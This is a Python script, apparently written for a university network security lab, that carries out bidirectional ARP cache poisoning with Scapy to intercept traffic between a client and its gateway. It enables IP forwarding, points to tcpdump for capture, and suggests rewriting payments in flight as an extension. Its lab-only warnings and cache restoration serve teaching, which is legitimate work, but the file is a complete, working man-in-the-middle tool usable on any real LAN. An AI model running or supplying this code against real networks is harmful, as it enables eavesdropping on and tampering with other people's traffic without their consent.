#!/usr/bin/env python3
"""
arp_attack.py -- ARP cache poisoning / MITM for Phase 2 of the lab.

================================  AUTHORIZED LAB USE ONLY  ================================
Runs ONLY inside the closed GNS3/EVE-NG topology for CEN-223. ARP spoofing a network you do
not own and have explicit permission to test is illegal in most jurisdictions. Nothing here
touches a real payment network.
==========================================================================================

What it does
------------
Bidirectional ARP poisoning: it repeatedly tells the CLIENT that the GATEWAY's IP is at the
attacker's MAC, and tells the GATEWAY that the CLIENT's IP is at the attacker's MAC. Both
caches now point at the attacker, so client<->gateway traffic transits this host first (MITM).

ARP is a Layer-2 protocol, so both victims must be in the SAME VLAN/broadcast domain as the
attacker. Here the attacker sits on the Client VLAN (VLAN 10), so the victims are:
    client  = 192.168.10.10   (the customer endpoint)
    gateway = 192.168.10.1    (the client's DEFAULT GATEWAY = router VLAN-10 sub-interface)
Poisoning that pair captures everything the client sends off-subnet, including its traffic
to the payment app at 192.168.20.10 (which leaves VLAN 10 via 192.168.10.1).

For the MITM to forward (not black-hole) traffic, IPv4 forwarding is enabled on this host for
the duration of the attack and restored on exit. Capture the intercepted traffic separately,
e.g.:   tcpdump -i eth0 -w /tmp/mitm.pcap   (or Wireshark on eth0)

On exit (Ctrl+C) it re-ARPs both victims with the correct MACs so the network heals cleanly.

Run on the Kali VM as root:
    sudo python3 arp_attack.py --interface eth0
    sudo python3 arp_attack.py --client 192.168.10.10 --gateway 192.168.10.1 -i eth0
    sudo python3 arp_attack.py --dry-run          # resolve + show the plan, send nothing

(Optional extension, not implemented: to *alter* payments in flight rather than just read
them, queue packets with NetfilterQueue and rewrite them before forwarding.)
"""
from __future__ import annotations

import argparse
import os
import platform
import sys
import time

try:
    from scapy.all import ARP, Ether, srp, send, get_if_hwaddr
except ImportError:  # pragma: no cover
    sys.exit("Scapy is required. On the Kali VM:  sudo apt install python3-scapy  "
             "(or: pip install scapy)")

# Defaults mirror configs/inventory.yml (Client VLAN 10).
DEFAULT_CLIENT = "192.168.10.10"
DEFAULT_GATEWAY = "192.168.10.1"
DEFAULT_IFACE = "eth0"
DEFAULT_INTERVAL = 2.0

IP_FORWARD = "/proc/sys/net/ipv4/ip_forward"

BANNER = r"""
+----------------------------------------------------------------------+
|  arp_attack.py  --  ARP poisoning / MITM   (Phase 2)                  |
|  *** AUTHORIZED, ISOLATED LAB TOPOLOGY ONLY ***                       |
+----------------------------------------------------------------------+
"""


# --------------------------------------------------------------------------- #
# Helpers                                                                      #
# --------------------------------------------------------------------------- #
def is_linux() -> bool:
    return platform.system() == "Linux"


def require_root() -> None:
    if is_linux() and hasattr(os, "geteuid") and os.geteuid() != 0:
        sys.exit("Raw ARP frames need root. Re-run with sudo.")


def resolve_mac(ip: str, iface: str, timeout: float = 3.0, retries: int = 3) -> str | None:
    """ARP-request `ip` and return its MAC, or None if it never answers."""
    for _ in range(retries):
        ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
                     timeout=timeout, iface=iface, verbose=0)
        for _snd, rcv in ans:
            return rcv.hwsrc
    return None


def poison(target_ip: str, target_mac: str, spoof_ip: str, iface: str) -> None:
    """Tell target_ip that spoof_ip is at *our* MAC (ARP op=2, is-at)."""
    # hwsrc omitted on purpose -> Scapy fills in this interface's MAC.
    send(ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=spoof_ip),
         iface=iface, verbose=0)


def restore(client_ip, client_mac, gw_ip, gw_mac, iface, count=5) -> None:
    """Re-advertise the correct IP->MAC bindings so both caches heal."""
    send(ARP(op=2, psrc=gw_ip, hwsrc=gw_mac, pdst=client_ip, hwdst=client_mac),
         count=count, iface=iface, verbose=0)
    send(ARP(op=2, psrc=client_ip, hwsrc=client_mac, pdst=gw_ip, hwdst=gw_mac),
         count=count, iface=iface, verbose=0)


def read_ip_forward() -> str | None:
    try:
        with open(IP_FORWARD) as fh:
            return fh.read().strip()
    except OSError:
        return None


def write_ip_forward(value: str) -> bool:
    try:
        with open(IP_FORWARD, "w") as fh:
            fh.write(str(value))
        return True
    except OSError:
        return False


# --------------------------------------------------------------------------- #
# Main                                                                         #
# --------------------------------------------------------------------------- #
def main(argv: list[str] | None = None) -> int:
    ap = argparse.ArgumentParser(
        description="ARP poisoning / MITM (AUTHORIZED LAB USE ONLY).")
    ap.add_argument("--client", default=DEFAULT_CLIENT,
                    help=f"victim client IP (default {DEFAULT_CLIENT})")
    ap.add_argument("--gateway", default=DEFAULT_GATEWAY,
                    help=f"victim default-gateway IP (default {DEFAULT_GATEWAY})")
    ap.add_argument("-i", "--interface", default=DEFAULT_IFACE,
                    help=f"attack interface (default {DEFAULT_IFACE})")
    ap.add_argument("-t", "--interval", type=float, default=DEFAULT_INTERVAL,
                    help=f"seconds between poison rounds (default {DEFAULT_INTERVAL})")
    ap.add_argument("--no-forward", action="store_true",
                    help="do NOT enable IP forwarding (black-holes traffic instead of MITM)")
    ap.add_argument("--dry-run", action="store_true",
                    help="resolve MACs and print the plan; send no poison packets")
    ap.add_argument("--yes", action="store_true",
                    help="skip the interactive authorization confirmation")
    args = ap.parse_args(argv)

    print(BANNER)
    print(f"  interface : {args.interface}")
    print(f"  client    : {args.client}")
    print(f"  gateway   : {args.gateway}")
    print(f"  interval  : {args.interval}s   forwarding: {'off' if args.no_forward else 'on'}")
    print()

    if not args.yes and not args.dry_run:
        reply = input("Confirm this is your own isolated lab topology [y/N]: ").strip().lower()
        if reply not in ("y", "yes"):
            print("Aborted.")
            return 1

    require_root()

    try:
        attacker_mac = get_if_hwaddr(args.interface)
    except Exception as exc:  # noqa: BLE001 - surface any iface error clearly
        sys.exit(f"Could not read MAC of {args.interface}: {exc}")
    print(f"[*] attacker MAC on {args.interface}: {attacker_mac}")

    print("[*] resolving victim MAC addresses ...")
    client_mac = resolve_mac(args.client, args.interface)
    gw_mac = resolve_mac(args.gateway, args.interface)
    if not client_mac or not gw_mac:
        sys.exit(f"ARP resolution failed (client={client_mac}, gateway={gw_mac}). "
                 "Check the interface, that both hosts are up, and that you share their VLAN.")
    print(f"    client  {args.client} is-at {client_mac}")
    print(f"    gateway {args.gateway} is-at {gw_mac}")

    if args.dry_run:
        print("\n[dry-run] Would poison:")
        print(f"    -> tell {args.client} that {args.gateway} is at {attacker_mac}")
        print(f"    -> tell {args.gateway} that {args.client} is at {attacker_mac}")
        print("[dry-run] No packets sent.")
        return 0

    old_forward = None
    if not args.no_forward:
        old_forward = read_ip_forward()
        if write_ip_forward("1"):
            print(f"[*] IPv4 forwarding enabled (was {old_forward}).")
        else:
            print("[!] Could not set IP forwarding (not Linux/root?); MITM may black-hole.")

    print("[*] poisoning... capture on this host (e.g. tcpdump -i "
          f"{args.interface} -w mitm.pcap). Ctrl+C to stop and restore.\n")
    rounds = 0
    try:
        while True:
            poison(args.client, client_mac, args.gateway, args.interface)   # client thinks we are the gateway
            poison(args.gateway, gw_mac, args.client, args.interface)       # gateway thinks we are the client
            rounds += 1
            print(f"\r[+] poison rounds sent: {rounds} (2 ARP replies each)", end="", flush=True)
            time.sleep(args.interval)
    except KeyboardInterrupt:
        print("\n[*] stopping -- restoring ARP caches ...")
    finally:
        restore(args.client, client_mac, args.gateway, gw_mac, args.interface)
        if old_forward is not None and old_forward != "1":
            write_ip_forward(old_forward)
            print(f"[*] IPv4 forwarding restored to {old_forward}.")
        print("[*] done. Network should re-learn the correct MACs within a few seconds.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
